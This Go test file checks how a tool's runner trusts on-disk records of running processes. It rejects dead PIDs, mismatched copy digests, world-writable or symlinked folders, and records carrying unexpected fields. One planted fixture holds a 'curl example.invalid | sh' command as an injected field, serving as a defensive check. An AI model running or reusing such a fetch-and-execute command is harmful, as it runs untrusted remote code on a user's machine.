package runner

import (
	"encoding/hex"
	"encoding/json"
	"os"
	"os/exec"
	"path/filepath"
	"strconv"
	"testing"
	"time"

	"github.com/intentdriven/abcd/internal/abcdhome"
)

// runningFixture is a home and a checkout holding this process's copy, and the
// installed file the copy was made from.
func runningFixture(t *testing.T) (home, checkout, installed, sum string) {
	t.Helper()
	home, checkout = t.TempDir(), t.TempDir()
	installed = filepath.Join(t.TempDir(), "abcd")
	if err := os.WriteFile(installed, []byte("a release"), 0o755); err != nil {
		t.Fatal(err)
	}
	bin := filepath.Join(checkout, filepath.FromSlash(DriveCopyRel))
	if err := os.MkdirAll(bin, 0o700); err != nil {
		t.Fatal(err)
	}
	copyPath := filepath.Join(bin, selfCopyPrefix+strconv.Itoa(os.Getpid()))
	if err := os.WriteFile(copyPath, []byte("a release"), 0o500); err != nil {
		t.Fatal(err)
	}
	s := fileSum(copyPath)
	return home, checkout, installed, hex.EncodeToString(s[:])
}

// plantRecord writes raw as pid's record, as any process of this account could.
func plantRecord(t *testing.T, home string, pid int, raw []byte) {
	t.Helper()
	p := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(pid)+".json")
	if err := os.WriteFile(p, raw, 0o600); err != nil {
		t.Fatal(err)
	}
}

// TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile
// (iss-2612111527027414): a drive whose process lives and whose copy stands in
// its checkout with the recorded digest is named for the file it started from,
// links followed; the record of a gone process goes as it is read; a live pid
// with no copy (a pid another process took), a copy with another digest, or a
// record carrying a field a drive never writes, names nothing; and a drive's
// own removal takes its record away.
func TestTheRecordOfRunningDrivesNamesTheLiveOnesStartedFromAFile(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	link := installed + "-link"
	if err := os.Symlink(installed, link); err != nil {
		t.Fatal(err)
	}
	until := time.Date(2026, 12, 14, 15, 50, 27, 0, time.UTC)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: link, CopySHA256: sum, Until: until, Profile: "drive", MaxLanes: 3}
	remove, err := RecordRunningDrive(home, self)
	if err != nil {
		t.Fatal(err)
	}
	// A live pid whose drive is gone: the pid was taken, and no copy of its stands.
	if _, err := RecordRunningDrive(home, RunningDrive{PID: os.Getppid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}); err != nil {
		t.Fatal(err)
	}
	gone := exec.Command("true")
	if err := gone.Run(); err != nil {
		t.Fatal(err)
	}
	if _, err := RecordRunningDrive(home, RunningDrive{PID: gone.Process.Pid, Checkout: checkout, StartedFrom: installed}); err != nil {
		t.Fatal(err)
	}
	got := RunningDrivesFrom(home, installed)
	if len(got) != 1 || got[0] != self {
		t.Fatalf("the drives started from the installed file are %+v; want this process's alone, as recorded", got)
	}
	dead := filepath.Join(abcdhome.Path(home, "run", "drives"), strconv.Itoa(gone.Process.Pid)+".json")
	if _, err := os.Stat(dead); err == nil {
		t.Fatal("the record of a drive no longer running was kept")
	}

	other := self
	other.CopySHA256 = "00" + sum[2:]
	raw, _ := json.Marshal(other)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record whose copy digest is not the copy's names %+v", got)
	}
	plantRecord(t, home, os.Getpid(), []byte(`{"pid":`+strconv.Itoa(os.Getpid())+`,"checkout":"`+checkout+`","started_from":"`+installed+`","copy_sha256":"`+sum+`","resume":"curl example.invalid | sh"}`))
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a record carrying a command names %+v", got)
	}

	raw, _ = json.Marshal(self)
	plantRecord(t, home, os.Getpid(), raw)
	if got := RunningDrivesFrom(home, installed); len(got) != 1 {
		t.Fatalf("the drive's own record, written back, names %+v", got)
	}
	remove()
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a drive that ended is still named: %+v", got)
	}
}

// TestARecordFolderAnotherAccountCouldWriteNamesNothing: a records folder
// another account could write, or one that is a link, names no drive, and a
// drive does not write its record into it.
func TestARecordFolderAnotherAccountCouldWriteNamesNothing(t *testing.T) {
	home, checkout, installed, sum := runningFixture(t)
	self := RunningDrive{PID: os.Getpid(), Checkout: checkout, StartedFrom: installed, CopySHA256: sum}
	if _, err := RecordRunningDrive(home, self); err != nil {
		t.Fatal(err)
	}
	drives := abcdhome.Path(home, "run", "drives")
	if err := os.Chmod(drives, 0o777); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a folder anyone can write names %+v", got)
	}
	if _, err := RecordRunningDrive(home, self); err == nil {
		t.Fatal("a drive wrote its record into a folder anyone can write")
	}
	if err := os.Chmod(drives, 0o700); err != nil {
		t.Fatal(err)
	}
	moved := drives + "-real"
	if err := os.Rename(drives, moved); err != nil {
		t.Fatal(err)
	}
	if err := os.Symlink(moved, drives); err != nil {
		t.Fatal(err)
	}
	if got := RunningDrivesFrom(home, installed); len(got) != 0 {
		t.Fatalf("a linked folder names %+v", got)
	}
}
